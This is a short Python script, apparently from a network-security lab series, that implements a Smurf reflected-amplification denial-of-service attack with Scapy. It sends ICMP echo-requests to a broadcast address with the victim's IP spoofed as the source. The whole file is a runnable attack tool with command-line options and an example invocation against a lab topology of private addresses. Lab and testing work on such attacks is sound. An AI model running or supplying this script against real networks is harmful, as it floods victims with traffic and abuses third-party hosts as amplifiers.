#!/usr/bin/env python3
"""
Attack 4: Smurf — Reflected Amplification DDoS
================================================
Sends ICMP echo-requests to a broadcast address with the source IP spoofed
to the victim's address. Every host on the broadcast domain replies to the
victim → amplified flood.

Topology context:
  Attacker  : internet (10.2.0.2)
  Victim    : ws2 (10.1.0.2) or ws3 (10.1.0.3)
  Broadcast : 10.12.0.255  (all DMZ servers reply to victim)
              10.1.0.255   (workstations reply to each other)

Example:
  sudo python3 attack4_smurf.py --victim 10.1.0.2 --broadcast 10.12.0.255 --count 500
"""

import argparse
from scapy.all import IP, ICMP, send

def smurf(victim_ip, broadcast, count, verbose):
    print(f"[*] Smurf: spoofed src={victim_ip} → broadcast={broadcast} ({count} pkts)")
    pkt = IP(src=victim_ip, dst=broadcast) / ICMP(type=8)
    for i in range(1, count + 1):
        send(pkt, verbose=False)
        if verbose and i % 100 == 0:
            print(f"  {i}/{count} broadcast pings sent…")
    print(f"[+] Done. Victim {victim_ip} should be flooded with echo-replies.")

if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="Smurf Reflected DDoS (Scapy)")
    ap.add_argument("--victim",    default="10.1.0.2",   help="Victim IP (spoofed src)")
    ap.add_argument("--broadcast", default="10.12.0.255",help="Broadcast address of amplifier network")
    ap.add_argument("--count",     type=int, default=500,help="Number of packets (default: 500)")
    ap.add_argument("--verbose",   action="store_true")
    args = ap.parse_args()
    smurf(args.victim, args.broadcast, args.count, args.verbose)
